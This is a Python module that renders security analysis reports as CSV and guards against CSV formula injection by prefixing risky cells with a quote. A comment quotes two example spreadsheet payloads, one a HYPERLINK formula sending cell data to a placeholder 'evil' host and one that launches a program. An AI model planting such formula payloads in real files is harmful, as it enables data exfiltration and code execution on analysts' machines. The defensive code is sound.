"""Flat CSV report export for spreadsheet/SIEM import.

Reuses `json_report.build_siem_events` so the CSV describes the exact
same events, with the exact same field meanings, as the JSON export —
one source of truth for "what is an event" shared across both formats.
"""

from __future__ import annotations

import csv
import io

from src.core.models import AnalysisReport
from src.reporting.json_report import build_siem_events

# Fixed column order: spreadsheet/SIEM tools expect stable columns, not a
# variable set depending on which fields happen to be present on which
# event — list-valued fields (tags, recommendations) are joined with "; "
# since CSV cells can't hold structured data.
_COLUMNS = (
    "event_id",
    "source_type",
    "severity_label",
    "severity",
    "cat",
    "signature_id",
    "name",
    "msg",
    "mitre_technique",
    "confidence",
    "requires_immediate_action",
    "rt",
    "src",
    "dst",
    "spt",
    "dpt",
    "suser",
    "shost",
    "requestMethod",
    "request",
    "fname",
    "tags",
    "recommendations",
    "model_used",
    "from_cache",
    "degraded",
    "raw_log",
)

_LIST_FIELDS = {"tags", "recommendations"}

# A cell that starts with one of these is interpreted as a formula by
# Excel, LibreOffice and Google Sheets (CWE-1236, "CSV injection"). Report
# cells carry attacker-controlled log content, so e.g. a username of
# `=HYPERLINK("http://evil/?"&A1,"x")` or `+cmd|' /C calc'!A0` would
# execute (exfiltrate data, launch programs) when an analyst opens the
# file. Tab and carriage return are included because some spreadsheet
# apps strip them before evaluating the cell.
_FORMULA_TRIGGERS = ("=", "+", "-", "@", "\t", "\r")


def _defang(value: object) -> object:
    """Prefix text that could be read as a formula with `'` (OWASP's
    recommended mitigation), forcing spreadsheets to treat it as text.

    Only strings are touched: numeric columns (severity score,
    confidence) stay numeric. The JSON export is deliberately left
    unmodified - it is a data format that spreadsheets do not evaluate.
    """
    if isinstance(value, str) and value.startswith(_FORMULA_TRIGGERS):
        return "'" + value
    return value


def render(report: AnalysisReport) -> str:
    """Render `report` as CSV text, ready to write to a file."""
    events = build_siem_events(report)
    buffer = io.StringIO()
    writer = csv.DictWriter(buffer, fieldnames=_COLUMNS, extrasaction="ignore")
    writer.writeheader()
    for event in events:
        row = dict(event)
        for field in _LIST_FIELDS:
            value = row.get(field)
            if isinstance(value, list):
                row[field] = "; ".join(str(v) for v in value)
        writer.writerow({column: _defang(cell) for column, cell in row.items()})
    return buffer.getvalue()
